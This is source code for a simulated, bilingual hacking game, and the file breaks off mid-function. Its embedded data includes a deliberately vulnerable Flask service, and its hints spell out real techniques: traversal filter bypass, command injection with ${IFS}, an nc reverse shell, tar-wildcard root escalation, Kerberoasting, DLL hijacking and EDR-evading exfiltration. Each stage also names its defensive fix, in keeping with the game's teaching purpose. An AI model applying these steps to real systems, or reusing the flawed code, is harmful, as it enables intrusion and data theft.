/* ════════════════════════════════════════
   BUDA-SYS CYBERSPACE — simulation core (no DOM, no network)

   Everything here is fiction: hosts, files, tools and "implants" are plain
   objects in memory. Commands mimic the look of real tools but never run
   anything, open a socket or produce a usable artefact.

   create(save, getLang) -> { exec(line), prompt(), complete(text), state, ... }
════════════════════════════════════════ */
(function (root) {
  'use strict';

  var VERSION = 2;
  var ME = '10.66.0.13', EDGE = '10.66.7.20', FS = '172.16.50.21', DC = '172.16.50.5';
  var TELE = '/opt/telemetry', SPOOL = '/opt/telemetry/spool';
  var LOTUS = 'C:\\ProgramData\\Lotus', VAULT = 'D:\\Vault';
  var ELF_BASH = '\x7fELF bash', ELF_TRAP = '\x7fELF lotus-diag';

  /* ── SHA-256 / HMAC, so in-game JWTs are genuine HS256 tokens ── */
  function sha256(input) {
    var K = [], H = [], n = 2, i, j;
    function frac(x) { return ((x - Math.floor(x)) * 4294967296) | 0; }
    while (K.length < 64) {
      var prime = true;
      for (i = 2; i * i <= n; i++) if (n % i === 0) { prime = false; break; }
      if (prime) { if (H.length < 8) H.push(frac(Math.sqrt(n))); K.push(frac(Math.cbrt(n))); }
      n++;
    }
    var m = input.slice(), len = input.length * 8;
    m.push(128); while (m.length % 64 !== 56) m.push(0);
    for (i = 7; i >= 0; i--) m.push(i > 3 ? 0 : (len >>> (i * 8)) & 255);
    function rr(x, c) { return (x >>> c) | (x << (32 - c)); }
    for (i = 0; i < m.length; i += 64) {
      var w = [], a = H.slice();
      for (j = 0; j < 64; j++) {
        if (j < 16) w[j] = (m[i + j * 4] << 24) | (m[i + j * 4 + 1] << 16) | (m[i + j * 4 + 2] << 8) | m[i + j * 4 + 3];
        else {
          var x = w[j - 15], y = w[j - 2];
          w[j] = (w[j - 16] + (rr(x, 7) ^ rr(x, 18) ^ (x >>> 3)) + w[j - 7] + (rr(y, 17) ^ rr(y, 19) ^ (y >>> 10))) | 0;
        }
        var t1 = (a[7] + (rr(a[4], 6) ^ rr(a[4], 11) ^ rr(a[4], 25)) + ((a[4] & a[5]) ^ (~a[4] & a[6])) + K[j] + w[j]) | 0;
        var t2 = ((rr(a[0], 2) ^ rr(a[0], 13) ^ rr(a[0], 22)) + ((a[0] & a[1]) ^ (a[0] & a[2]) ^ (a[1] & a[2]))) | 0;
        a = [(t1 + t2) | 0, a[0], a[1], a[2], (a[3] + t1) | 0, a[4], a[5], a[6]];
      }
      for (j = 0; j < 8; j++) H[j] = (H[j] + a[j]) | 0;
    }
    var out = [];
    H.forEach(function (h) { out.push((h >>> 24) & 255, (h >>> 16) & 255, (h >>> 8) & 255, h & 255); });
    return out;
  }
  function bytes(s) { s = unescape(encodeURIComponent(s)); var b = []; for (var i = 0; i < s.length; i++) b.push(s.charCodeAt(i)); return b; }
  function b64u(b) { return btoa(String.fromCharCode.apply(null, b)).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, ''); }
  function unb64u(s) { return atob(s.replace(/-/g, '+').replace(/_/g, '/')); }
  function hmac(key, msg) {
    var k = bytes(key), ip = [], op = [];
    if (k.length > 64) k = sha256(k);
    for (var i = 0; i < 64; i++) { ip.push((k[i] || 0) ^ 54); op.push((k[i] || 0) ^ 92); }
    return sha256(op.concat(sha256(ip.concat(bytes(msg)))));
  }
  function signJwt(secret, claims) {
    var h = b64u(bytes('{"alg":"HS256","typ":"JWT"}')) + '.' + b64u(bytes(JSON.stringify(claims)));
    return h + '.' + b64u(hmac(secret, h));
  }

  /* ── Helpers ── */
  function own(o, k) { return Object.prototype.hasOwnProperty.call(o, k) ? o[k] : undefined; }
  function rng(seed) { return function () { seed = (seed + 0x6D2B79F5) | 0; var t = Math.imul(seed ^ (seed >>> 15), 1 | seed); t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t; return ((t ^ (t >>> 14)) >>> 0) / 4294967296; }; }
  function pad(s, n) { s = String(s); while (s.length < n) s += ' '; return s; }
  function rev(s) { return s.split('').reverse().join(''); }
  function globRe(g) { return new RegExp('^' + g.replace(/[.+?^${}()|[\]\\]/g, '\\$&').replace(/\*/g, '.*') + '$', 'i'); }

  /* ── A new run: every secret is randomised ── */
  function fresh() {
    var r = rng((Math.random() * 4294967296) | 0);
    function pick(a) { return a[Math.floor(r() * a.length)]; }
    function hex(n) { var s = ''; while (s.length < n) s += Math.floor(r() * 16).toString(16); return s; }
    var v = {
      port: 41000 + Math.floor(r() * 18000),
      secret: pick(['koan', 'zazen', 'mudra']) + '-' + hex(14),
      mirrorPass: pick(['M1rr0r', 'S1l3nt', 'H0ll0w']) + '-' + hex(6) + '#',
      word: pick(['Samsara', 'Satori', 'Dharma', 'Bodhi']),
      year: 2019 + Math.floor(r() * 6), sym: pick(['!', '#', '@', '$']),
      dll: pick(['lotuscrypt.dll', 'petalcfg.dll', 'sutratlm.dll']),
      exp: pick(['LotusInit', 'PetalStart', 'SutraOpen']),
      pipe: pick(['lotus_tlm', 'petal_sync', 'sutra_bus']) + '_' + hex(3),
      minSleep: pick([45, 60, 75]), minJitter: pick([25, 30, 35]), dlp: pick([256, 384, 512]),
      tgs: hex(96), flag: 'BHS{gl4ss_l0tus_' + hex(8) + '}', key: hex(48)
    };
    v.deployPass = v.word + v.year + v.sym;
    var s = {
      version: VERSION, v: v, heat: 0, burns: 0, hints: 0, hintAt: {}, stage: 0, clock: 0, f: {},
      started: Date.now(), ended: 0, cur: 0, log: [],
      sess: [{ host: 'void', user: 'ghost', cwd: '/home/ghost', up: [] }], fs: buildFs(v)
    };
    s.snap = snapshot(s);
    return s;
  }
  function snapshot(s) {
    return JSON.stringify({ stage: s.stage, clock: s.clock, f: s.f, cur: s.cur, sess: s.sess, fs: s.fs });
  }

  function buildFs(v) {
    function F(c, o, m) { return { c: c, o: o || 'root', m: m || '644' }; }
    function D(o, m) { return { d: 1, o: o || 'root', m: m || '755' }; }
    var key = '-----BEGIN OPENSSH PRIVATE KEY-----\n' + v.key + '\n-----END OPENSSH PRIVATE KEY-----\n';
    var w = {}, e = {}, k = {};

    /* the player's machine */
    k['/home/ghost'] = D('ghost'); k['/home/ghost/loot'] = D('ghost'); k['/tmp'] = D('root', '777');
    k['/home/ghost/briefing.txt'] = F({
      en: 'TARGET   BUDA-SYS // edge.buda-sys.void (' + EDGE + ')\nGOAL     Reach the vault. Copy what is real. Lock it. Leave.\nRULE     If the trace hits 100 they burn you back to the last safe point.\n\nEvery tool here has a short manual:  man <tool>.   help  lists them.\nThe browser has tools of its own. Read everything: they write more than they should.\n                                                        -- KOAN',
      es: 'OBJETIVO  BUDA-SYS // edge.buda-sys.void (' + EDGE + ')\nMISIÓN    Llega a la bóveda. Copia lo que sea real. Ciérrala. Vete.\nREGLA     Si el rastreo llega a 100, te queman y vuelves al último punto seguro.\n\nCada herramienta tiene un manual corto:  man <herramienta>.   help  las lista.\nEl navegador tiene sus propias herramientas. Léelo todo: escriben más de lo que deberían.\n                                                        -- KOAN'
    }, 'ghost');
    k['/usr/share/wordlists/rockyou.txt'] = F('123456\npassword\niloveyou\nprincess\nrockyou\n[14344392 lines]\n');
    k['/etc/hosts'] = F('127.0.0.1 localhost\n' + EDGE + ' edge.buda-sys.void\n');

    /* edge */
    e['/etc/passwd'] = F('root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33::/var/www:/usr/sbin/nologin\ntelemetry:x:998:998::' + TELE + ':/bin/bash\nmirror:x:1001:1001::/home/mirror:/bin/bash\n');
    e['/etc/shadow'] = F('root:$y$j9T$locked:20000:0:99999:7:::\nmirror:!:20000::::::\n', 'root', '600');
    e['/etc/hostname'] = F('edge\n');
    e['/etc/hosts'] = F('127.0.0.1 localhost\n172.16.50.10 edge.buda.void edge\n' + FS + ' buda-fs01.buda.void buda-fs01 intranet.buda.void\n' + DC + ' buda-dc01.buda.void buda-dc01\n');
    e['/etc/iptables/rules.v4'] = F('*filter\n:INPUT DROP\n-A INPUT -p tcp -m multiport --dports 22,80,' + v.port + ' -j ACCEPT\n:OUTPUT DROP\n-A OUTPUT -d 172.16.50.0/24 -j ACCEPT\n-A OUTPUT -p tcp --dport 443 -j ACCEPT\n-A OUTPUT -j LOG --log-prefix "EGRESS-DENY "\nCOMMIT\n');
    e['/etc/ssh/sshd_config'] = F('Port 22\nPasswordAuthentication no\nPermitRootLogin no\nAllowUsers mirror\nAllowTcpForwarding yes\n');
    e['/etc/crontab'] = F('# see /etc/cron.d\n');
    e['/etc/cron.d/telemetry-rotate'] = F('# rotate collector spool\n*/5 * * * * root cd ' + SPOOL + ' && tar -czf /var/backups/spool.tgz *\n');
    e['/bin/bash'] = F(ELF_BASH, 'root', '755');
    e['/usr/local/bin/lotus-diag'] = F(ELF_TRAP, 'root', '4755');
    e['/tmp'] = D('root', '777'); e['/root'] = D('root', '700'); e['/home/mirror'] = D('mirror', '700'); e['/home/mirror/.ssh'] = D('mirror', '700');
    e[TELE] = D('telemetry'); e[SPOOL] = D('telemetry'); e[TELE + '/reports'] = D('telemetry');
    e[TELE + '/reports/daily.txt'] = F('probes: 1422   dropped: 3   status: calm\n', 'telemetry');
    e[SPOOL + '/probe-001.dat'] = F('..binary..', 'telemetry'); e[SPOOL + '/probe-002.dat'] = F('..binary..', 'telemetry');
    e[TELE + '/.env'] = F('COLLECTOR_PORT=' + v.port + '\nJWT_ALG=HS256\nJWT_SECRET=' + v.secret + '\n', 'telemetry', '600');
    e[TELE + '/app.py'] = F([
      'import os, re, jwt, subprocess',
      'from flask import Flask, request, abort',
      'REPORTS = "' + TELE + '/reports/"',
      'SECRET  = os.environ["JWT_SECRET"]        # loaded from .env',
      '',
      '@app.get("/api/v1/report")',
      'def report():',
      '    name = request.args["file"]',
      '    if name.startswith("/"): abort(400)',
      '    name = name.replace("../", "")        # traversal fixed, ticket #441',
      '    return open(REPORTS + name).read()',
      '',
      '@app.get("/api/v1/diag")                   # internal use',
      'def diag():',
      '    tok = request.headers["Authorization"].removeprefix("Bearer ")',
      '    who = jwt.decode(tok, SECRET, algorithms=["HS256"], audience="edge")',
      '    if who.get("role") != "operator": abort(403)',
      '    host = request.args["host"]',
      '    if re.search(r"[ ;&\\n]", host): abort(400)   # no shell tricks',
      '    return subprocess.getoutput("ping -c1 " + host)', ''
    ].join('\n'), 'telemetry');
    e['/var/mail/telemetry'] = F({
      en: 'From: ops\nSubject: spool\n\nThe integrity sweep now runs with every rotation and flags strange files it finds\nin the spool. If you drop something there, take it out before the NEXT rotation.\nAnd stop running lotus-diag "to see what it does". You know what it does.\n',
      es: 'De: ops\nAsunto: spool\n\nEl barrido de integridad ahora corre con cada rotación y marca los archivos raros\nque encuentra en el spool. Si dejas algo ahí, quítalo antes de la SIGUIENTE rotación.\nY deja de ejecutar lotus-diag "para ver qué hace". Ya sabes lo que hace.\n'
    }, 'telemetry', '600');
    e['/home/mirror/.ssh/id_ed25519'] = F(key, 'mirror', '600');
    e['/opt/mirror'] = D('root', '700');
    e['/opt/mirror/sync.conf'] = F('[target]\nhost   = buda-fs01.buda.void\ndomain = buda.void\nuser   = svc_mirror\nsecret = ' + btoa(rev(v.mirrorPass)) + '\n', 'root', '600');
    e['/opt/mirror/sync.py'] = F('def unseal(s):\n    # "encryption" -- TODO: use a real vault\n    return base64.b64decode(s).decode()[::-1]\n', 'root', '600');
    e['/opt/lotus'] = D('root', '700');
    e['/opt/lotus/policy.yml'] = F([
      '# LOTUS-EYE -- endpoint policy, segment 172.16.50.0/24',
      'egress:', '  buda-fs01: { internet: deny, dns_external: deny }   # named pipes inside the segment only',
      'modules:', '  unsigned_exe: quarantine', '  dll_from_signed_parent: log_only',
      'pipes:', '  baseline: [spoolss, srvsvc, ' + v.pipe + ']', '  other: alert',
      'beaconing:', '  alert_if_interval_below: ' + v.minSleep + 's', '  alert_if_jitter_below: ' + v.minJitter + '%',
      'dlp:', '  alert_if_rate_above: ' + v.dlp + 'KB/min',
      'deception:', '  canary_files: 3        # names are NOT documented. auditing is set on each one.', '  canary_accounts: 1     # privileged on paper, never used', ''
    ].join('\n'), 'root', '600');

    /* fs01 */
    function W(c, acl, extra) { return Object.assign({ c: c, acl: acl || 'BUILTIN\\Users:(RX)' }, extra); }
    w['C:\\Users\\svc_deploy'] = { d: 1, acl: 'BUDA\\svc_deploy:(F)' };
    w['C:\\Users\\svc_deploy\\Documents'] = { d: 1, acl: 'BUDA\\svc_deploy:(F)' };
    w['C:\\Users\\svc_deploy\\Documents\\todo.txt'] = W({
      en: 'LotusUpdater complains on every run since the last release. Same missing module.\nIt still works, so nobody cares. Check its log in ' + LOTUS + ' when there is time.\n',
      es: 'LotusUpdater se queja en cada ejecución desde la última versión. Siempre el mismo módulo.\nComo sigue funcionando, a nadie le importa. Mirar su log en ' + LOTUS + ' cuando haya tiempo.\n'
    });
    w[LOTUS] = { d: 1, acl: 'BUDA\\svc_deploy:(M)  BUILTIN\\Users:(RX)  NT AUTHORITY\\SYSTEM:(F)' };
    w[LOTUS + '\\updater.exe'] = W('MZ signed');
    w[LOTUS + '\\lotus_core.dll'] = W('MZ signed');
    w[LOTUS + '\\updater.log'] = W('[00:05:00] LotusUpdater start, user=SYSTEM, signer="BUDA-SYS Code CA"\n[00:05:00] load lotus_core.dll ... ok\n[00:05:00] load ' + v.dll + ' ... 0x7E module not found\n[00:05:00] resolve ' + v.dll + '!' + v.exp + ' ... skipped\n[00:05:01] done (degraded). next run in 5 min\n');
    w[VAULT] = { d: 1, acl: 'BUDA\\Vault-Ops:(RX)  NT AUTHORITY\\SYSTEM:(F)', sys: 1 };
    function V(n, c, kb, canary) { w[VAULT + '\\' + n] = W(c, 'NT AUTHORITY\\SYSTEM:(F)', { sys: 1, kb: kb, canary: canary ? 1 : 0 }); }
    V('README.txt', { en: 'Two of these files matter. Others are watching you.\n', es: 'Dos de estos archivos importan. Otros te están mirando.\n' }, 1);
    V('lotus_core.db', 'SQLite format 3 [binary]', 43008); V('identity_map.csv', 'id,alias,origin\n[8112 rows]\n', 9216);
    V('lotus_core_final.db', 'SQLite format 3 [binary]', 40960, 1); V('passwords_2026.xlsx', 'PK [binary]', 88, 1); V('wallet_seed.txt', 'abandon ability able about ...\n', 1, 1);
    return { void: k, edge: e, fs01: w };
  }

  /* ── Story ── */
  var STAGES = [
    { name: { en: 'The wall', es: 'El muro' }, obj: { en: 'Find the door they forgot to mention.', es: 'Encuentra la puerta que olvidaron mencionar.' }, tech: 'T1595 Active Scanning', fix: { en: 'Expose only what you need; alert on slow scans too.', es: 'Expón solo lo necesario; alerta también sobre escaneos lentos.' } },
    { name: { en: 'The crack', es: 'La grieta' }, obj: { en: 'Turn that service into a shell on the edge host.', es: 'Convierte ese servicio en una shell en el host edge.' }, tech: 'T1190 Exploit Public-Facing App', fix: { en: 'Resolve and check the final path; never build shell strings from input.', es: 'Resuelve y valida la ruta final; nunca armes comandos con datos del usuario.' } },
    { name: { en: 'The throne', es: 'El trono' }, obj: { en: 'Become root on edge. Leave nothing behind.', es: 'Conviértete en root en edge. No dejes rastro.' }, tech: 'T1053.003 Cron', fix: { en: 'No wildcards in root jobs over folders others can write to.', es: 'Sin comodines en tareas de root sobre carpetas donde otros escriben.' } },
    { name: { en: 'The tunnel', es: 'El túnel' }, obj: { en: 'Edge touches a hidden network. Route yourself into it.', es: 'Edge toca una red oculta. Ábrete camino hacia ella.' }, tech: 'T1090 Proxy', fix: { en: 'Disable TCP forwarding and isolate the DMZ from the internal network.', es: 'Desactiva el reenvío TCP y aísla la DMZ de la red interna.' } },
    { name: { en: 'The mask', es: 'La máscara' }, obj: { en: 'Steal an identity that can log in to BUDA-FS01.', es: 'Roba una identidad que pueda entrar en BUDA-FS01.' }, tech: 'T1558.003 Kerberoasting', fix: { en: 'Use gMSA accounts with long random passwords and AES only.', es: 'Usa cuentas gMSA con claves largas y aleatorias, y solo AES.' } },
    { name: { en: 'The seed', es: 'La semilla' }, obj: { en: 'Design an implant their EDR will tolerate. Become SYSTEM.', es: 'Diseña un implante que su EDR tolere. Conviértete en SYSTEM.' }, tech: 'T1574 Hijack Execution Flow', fix: { en: 'Folders used by SYSTEM services must not be writable by others.', es: 'Las carpetas que usa un servicio de SYSTEM no deben ser escribibles por otros.' } },
    { name: { en: 'The vault', es: 'La bóveda' }, obj: { en: 'Exfiltrate what is real, lock the vault, disconnect.', es: 'Extrae lo que es real, cierra la bóveda, desconéctate.' }, tech: 'T1041 Exfiltration · T1486 Impact', fix: { en: 'Canaries, offline backups and alerts on volume, not only on speed.', es: 'Archivos cebo, copias offline y alertas por volumen, no solo por velocidad.' } }
  ];
  var MARA = [
    { en: 'Odd. That is not one of our probes.', es: 'Qué raro. Esa no es una de nuestras sondas.' },
    { en: 'There is someone in here. I can hear you typing.', es: 'Aquí hay alguien. Te oigo teclear.' },
    { en: 'Almost got you. One more mistake, please.', es: 'Casi te tengo. Un error más, por favor.' }
  ];
  var OOPS = [
    { en: 'That was loud. Read first, type later.', es: 'Eso hizo ruido. Primero lee, luego escribe.' },
    { en: 'Her name is Kristal. She runs their night shift, and she just looked up.', es: 'Se llama Kristal. Lleva el turno de noche, y acaba de levantar la vista.' },
    { en: 'A lock that looks easy is usually a bell.', es: 'Una cerradura que parece fácil suele ser un timbre.' }
  ];
  var KOAN = [
    null,
    { en: 'A collector, listening where nobody looks. Make it talk.', es: 'Un colector, escuchando donde nadie mira. Hazlo hablar.' },
    { en: 'You are inside the wall. You are also nobody. Fix that.', es: 'Estás dentro del muro. También eres nadie. Arréglalo.' },
    { en: 'Root. Now read what only root can read, and look at the other network card.', es: 'Root. Ahora lee lo que solo root puede leer, y mira la otra tarjeta de red.' },
    { en: 'The tunnel holds. Switch on the browser proxy: they have an intranet. Speak softly.', es: 'El túnel aguanta. Activa el proxy del navegador: tienen una intranet. Habla bajo.' },
    { en: 'They see an employee. LOTUS-EYE sees everything else. Read their policy before you build.', es: 'Ellos ven a un empleado. LOTUS-EYE ve todo lo demás. Lee su política antes de construir.' },
    { en: 'SYSTEM. The vault is open... too open. Check who is watching each file before you touch it.', es: 'SYSTEM. La bóveda está abierta... demasiado. Mira quién vigila cada archivo antes de tocarlo.' }
  ];
  var HINTS = [
    [{ en: 'The default scan only checks the popular ports.', es: 'El escaneo por defecto solo mira los puertos populares.' },
     { en: 'All 65535 ports, but slowly: timing templates go from T0 to T5.', es: 'Los 65535 puertos, pero despacio: las plantillas van de T0 a T5.' }],
    [{ en: 'Open the new port in the browser: http://' + EDGE + ':<port>  It tells you its own endpoints.', es: 'Abre el puerto nuevo en el navegador: http://' + EDGE + ':<puerto>  Él mismo te cuenta sus endpoints.' },
     { en: 'The report filter removes "../" only once. What survives if you nest it?', es: 'El filtro de report quita "../" una sola vez. ¿Qué sobrevive si lo anidas?' },
     { en: 'Read app.py and .env in ' + TELE + '. Then sign your own token with jwtool: two claims matter.', es: 'Lee app.py y .env en ' + TELE + '. Luego firma tu propio token con jwtool: importan dos claims.' },
     { en: 'diag forbids space, ; and &. It does not forbid | nor ${IFS}.', es: 'diag prohíbe espacio, ; y &. No prohíbe | ni ${IFS}.' },
     { en: 'Only one outbound port is allowed (/etc/iptables/rules.v4). Listen there, then send nc back with -e.', es: 'Solo se permite un puerto de salida (/etc/iptables/rules.v4). Escucha ahí y manda nc de vuelta con -e.' }],
    [{ en: 'What does root do every five minutes, and in whose directory?', es: '¿Qué hace root cada cinco minutos, y en el directorio de quién?' },
     { en: 'tar ... *   A file name can look like an option. Look up: tar checkpoint wildcard.', es: 'tar ... *   Un nombre de archivo puede parecer una opción. Busca: tar checkpoint wildcard.' },
     { en: "Three files in the spool: your script, '--checkpoint=1' and '--checkpoint-action=exec=sh <script>'. Then: sleep 300.", es: "Tres archivos en el spool: tu script, '--checkpoint=1' y '--checkpoint-action=exec=sh <script>'. Luego: sleep 300." },
     { en: 'A script that sets the SUID bit on bash, then: bash -p. Remove your files before the next rotation.', es: 'Un script que ponga el bit SUID a bash y luego: bash -p. Borra tus archivos antes de la siguiente rotación.' }],
    [{ en: 'sshd_config says who may log in. Root can read that user\'s key.', es: 'sshd_config dice quién puede entrar. Root puede leer la clave de ese usuario.' },
     { en: 'loot the key, go back to your machine with bg, and fix the key permissions.', es: 'Haz loot de la clave, vuelve a tu máquina con bg y arregla los permisos de la clave.' },
     { en: 'ssh -i <key> -D 1080 mirror@' + EDGE, es: 'ssh -i <clave> -D 1080 mirror@' + EDGE }],
    [{ en: '/opt/mirror on edge holds a sealed credential and the code that unseals it.', es: '/opt/mirror en edge guarda una credencial sellada y el código que la abre.' },
     { en: 'Internal tools need proxychains in front. In the browser, switch the proxy on and sign in at http://intranet.buda.void', es: 'Las herramientas internas necesitan proxychains delante. En el navegador, activa el proxy y entra en http://intranet.buda.void' },
     { en: 'List SPN accounts before requesting tickets. One of them has never logged in: it is bait.', es: 'Lista las cuentas con SPN antes de pedir tickets. Una nunca ha iniciado sesión: es un cebo.' },
     { en: 'impacket-GetUserSPNs ... -request-user <account> -outputfile tgs.hash', es: 'impacket-GetUserSPNs ... -request-user <cuenta> -outputfile tgs.hash' },
     { en: "cewl builds the word list. hashcat -m 13100 -a 6 tgs.hash words.txt '?d?d?d?d?s'", es: "cewl crea el diccionario. hashcat -m 13100 -a 6 tgs.hash words.txt '?d?d?d?d?s'" }],
    [{ en: 'Read updater.log in ' + LOTUS + ', then check that folder with icacls.', es: 'Lee updater.log en ' + LOTUS + ' y luego revisa esa carpeta con icacls.' },
     { en: 'A signed SYSTEM process looks for a module that does not exist, in a folder you can write to.', es: 'Un proceso firmado de SYSTEM busca un módulo que no existe, en una carpeta donde puedes escribir.' },
     { en: '/opt/lotus/policy.yml on edge lists every threshold: channel, pipe, interval, jitter.', es: '/opt/lotus/policy.yml en edge lista cada umbral: canal, pipe, intervalo, jitter.' },
     { en: 'man forge. Build it on your machine, upload it to the folder, Start-Sleep 300.', es: 'man forge. Constrúyelo en tu máquina, súbelo a la carpeta, Start-Sleep 300.' }],
    [{ en: 'icacls ' + VAULT + '\\*  shows which files carry an audit entry.', es: 'icacls ' + VAULT + '\\*  muestra qué archivos llevan una entrada de auditoría.' },
     { en: 'exfil the two clean data files through the pipe, at or under the DLP rate in policy.yml.', es: 'exfil de los dos archivos de datos limpios por el pipe, sin pasar la tasa DLP de policy.yml.' },
     { en: 'lockdown ' + VAULT + ' --exclude a,b,c  (the three audited files), then disconnect.', es: 'lockdown ' + VAULT + ' --exclude a,b,c  (los tres archivos auditados), luego disconnect.' }]
  ];

  var MAN = {
    open: 'open <url>      open an address in the browser',
    nmap: 'nmap [-sS|-sT] [-p- | -p <ports>] [-T0..-T5] <host>',
    curl: "curl [-i] [-H 'Header: value'] [-u user:pass] '<url>'",
    gobuster: 'gobuster dir -u <url> -w <wordlist>',
    jwtool: 'jwtool sign --secret <key> --claim name=value [--claim ...]\njwtool decode <token>',
    nc: 'nc -lvnp <port>              listen\nnc <host> <port> -e <shell>  connect back',
    ssh: 'ssh -i <key> [-D <port>] user@host',
    proxychains: 'proxychains <command ...>    run a tool through the SOCKS tunnel',
    nxc: "nxc smb <host> -u <user> -p '<pass>' [--shares]",
    smbclient: "smbclient //<host>/<share> -U 'user%pass' -c 'ls' | -c 'get <file>'",
    'impacket-GetUserSPNs': "impacket-GetUserSPNs 'domain/user:pass' -dc-ip <ip> [-request | -request-user <acct>] [-outputfile <file>]",
    cewl: 'cewl <url> -w <file>        build a word list from a site',
    hashcat: "hashcat -m 13100 <hash> <wordlist>                  straight\nhashcat -m 13100 -a 6 <hash> <wordlist> '<mask>'    word + mask (?d digit, ?l lower, ?u upper, ?s symbol)",
    'evil-winrm': "evil-winrm -i <host> -u <user> -p '<pass>'",
    forge: 'forge build --format exe|dll --name <file> --export <symbol>\n            --channel https|dns|smb [--pipe <name>] --sleep <sec> --jitter <pct>\n[fiction: it writes a description of an implant, never code]',
    loot: 'loot <file>     copy a file from a compromised host to /home/ghost/loot',
    sessions: 'sessions        list sessions\nsessions -i <n> switch to one\nbg              go back to your own machine',
    upload: 'upload <file in your home> <remote folder>',
    icacls: 'icacls <path>   show permissions and audit entries',
    schtasks: 'schtasks /query',
    exfil: 'exfil <file> --via pipe|dns|https --rate <KB per min>',
    lockdown: 'lockdown <folder> [--exclude file1,file2]   [fiction: flips a flag inside the game]',
    sleep: 'sleep <seconds>    let time pass on the network'
  };
  var MASK = { '?d': /\d/, '?l': /[a-z]/, '?u': /[A-Z]/, '?s': /[^A-Za-z0-9]/, '?a': /./ };
  var SITE = {
    en: '<!doctype html>\n<title>BUDA-SYS</title>\n<h1>Silence is a protocol</h1>\n<p>We keep what others lose. From Samsara to Satori, from Dharma to Bodhi,\nevery packet returns to the Lotus.</p>\n<!-- see /changelog.txt before touching the collector -->\n',
    es: '<!doctype html>\n<title>BUDA-SYS</title>\n<h1>El silencio es un protocolo</h1>\n<p>Guardamos lo que otros pierden. De Samsara a Satori, de Dharma a Bodhi,\ncada paquete regresa al Loto.</p>\n<!-- ver /changelog.txt antes de tocar el colector -->\n'
  };

  var ALIAS = {};
  'vim vi ncat netstat ifconfig netexec crackmapexec GetUserSPNs.py ffuf proxychains4 gci get-childitem gc get-content get-process get-scheduledtask get-acl remove-item start-sleep download select-string'.split(' ').forEach(function (x) { ALIAS[x] = 1; });

  /* ═══════════ ENGINE ═══════════ */
  function create(save, getLang) {
    var S = (save && save.version === VERSION) ? save : fresh();
    var out = [], burned = false;

    function L(o) { return (o && typeof o === 'object') ? (getLang() === 'es' ? o.es : o.en) : o; }
    function T(en, es) { return getLang() === 'es' ? es : en; }
    function say(t, c) { out.push({ t: t, c: c || '' }); }
    function koan(t) { say('KOAN> ' + t, 'koan'); }
    function heat(n, why, id) { /* id: which scene the alert shows (detections.js) */
      if (S.f.done) return;
      S.heat = Math.min(100, S.heat + n);
      S.log.push({ n: n, id: id, why: why, stage: S.stage, at: Date.now() });
      say('[' + T('trace', 'rastreo') + ' +' + n + '] ' + why, 'heat');
      var was = S.heat - n;
      [25, 50, 75].forEach(function (lim, i) { if (was < lim && S.heat >= lim && S.heat < 100) say('KRISTAL@lotus-eye> ' + L(MARA[i]), 'mara'); });
      if (n >= 12 && S.heat < 100) koan(L(OOPS[S.log.length % OOPS.length]));
      if (S.heat >= 50 && S.heat < 100 && S.stage > 0 && !S.hunt && S.hunted !== S.stage) {
        S.hunt = (4096 + Math.floor(Math.random() * 61440)).toString(16); S.hunted = S.stage;
        say(T('!! She is tracing you. Cut her probe before time runs out:  cut ', '!! Te está rastreando. Corta su sonda antes de que se acabe el tiempo:  cut ') + S.hunt, 'burn');
      }
      if (S.heat >= 100) burned = true;
    }
    function advance(n) {
      if (S.stage >= n) return;
      S.stage = n; S.heat = Math.max(0, S.heat - 5); S.checkpoint = 1;
      say('', ''); say('── ' + (n + 1) + '/' + STAGES.length + '  ' + L(STAGES[n].name) + ' ──', 'stage');
      koan(L(KOAN[n]));
      say(T('Objective: ', 'Objetivo: ') + L(STAGES[n].obj), 'obj');
    }
    function burn() {
      burned = false; S.burns++; S.hunt = 0;
      Object.assign(S, JSON.parse(S.snap));
      S.heat = 30;
      say('', ''); say(T('██ TRACE COMPLETE — CONNECTION BURNED ██', '██ RASTREO COMPLETO — CONEXIÓN QUEMADA ██'), 'burn');
      koan(T('They closed that road. I pulled you back to the last safe point. Make less noise.', 'Cerraron ese camino. Te devolví al último punto seguro. Haz menos ruido.'));
    }

    /* ── Virtual file system ── */
    var NOFILE = function () { return T('No such file or directory', 'No existe el archivo o directorio'); };
    var DENIED = function () { return T('Permission denied', 'Permiso denegado'); };
    function isWin(c) { return c.host === 'fs01'; }
    function sep(c) { return isWin(c) ? '\\' : '/'; }
    function home(c) { return own({ ghost: '/home/ghost', root: '/root', telemetry: TELE, mirror: '/home/mirror' }, c.user) || '/'; }
    function norm(c, p) {
      if (isWin(c)) {
        p = p.replace(/\//g, '\\');
        if (!/^[a-z]:/i.test(p)) p = p[0] === '\\' ? 'C:' + p : c.cwd + '\\' + p;
        var w = []; p.split('\\').forEach(function (x) { if (!x || x === '.') return; if (x === '..') { if (w.length > 1) w.pop(); } else w.push(x); });
        w[0] = w[0].toUpperCase(); var full = w.join('\\');
        return Object.keys(S.fs.fs01).filter(function (k) { return k.toLowerCase() === full.toLowerCase(); })[0] || full;
      }
      if (p[0] === '~') p = home(c) + p.slice(1);
      if (p[0] !== '/') p = c.cwd + '/' + p;
      var a = []; p.split('/').forEach(function (x) { if (!x || x === '.') return; if (x === '..') a.pop(); else a.push(x); });
      if (a[0] === 'proc' && a[1] === 'self' && a[2] === 'cwd') a = TELE.slice(1).split('/').concat(a.slice(3));
      return '/' + a.join('/');
    }
    function base(p) { return p.split(/[\\/]/).pop(); }
    function parent(c, p) { var i = p.lastIndexOf(sep(c)); return i <= 0 ? '/' : p.slice(0, i); }
    function node(c, p) { return own(S.fs[c.host], p); }
    function kids(c, p) {
      var pre = (p === '/' ? '/' : p + sep(c)).toLowerCase(), set = {};
      Object.keys(S.fs[c.host]).forEach(function (k) { if (k.toLowerCase().indexOf(pre) === 0 && k.length > pre.length) set[k.slice(pre.length).split(sep(c))[0]] = 1; });
      return Object.keys(set).sort();
    }
    function isDir(c, p) { var n = node(c, p); return p === '/' || !!(n && n.d) || (!n && kids(c, p).length > 0); }
    function can(c, p, bit) {
      var n = node(c, p);
      if (isWin(c)) return c.user === 'SYSTEM' || !((n && n.sys) || p.toLowerCase().indexOf(VAULT.toLowerCase()) === 0);
      if (c.user === 'root') return true;
      /* every parent folder must be traversable */
      for (var q = parent(c, p); q !== '/'; q = parent(c, q)) { var d = node(c, q); if (d && d.o !== c.user && !(+d.m.slice(-1) & 1)) return false; }
      if (!n) return bit !== 2;
      var m = n.m.slice(-3);
      return !!(+m[n.o === c.user ? 0 : 2] & bit);
    }
    function read(c, p) {
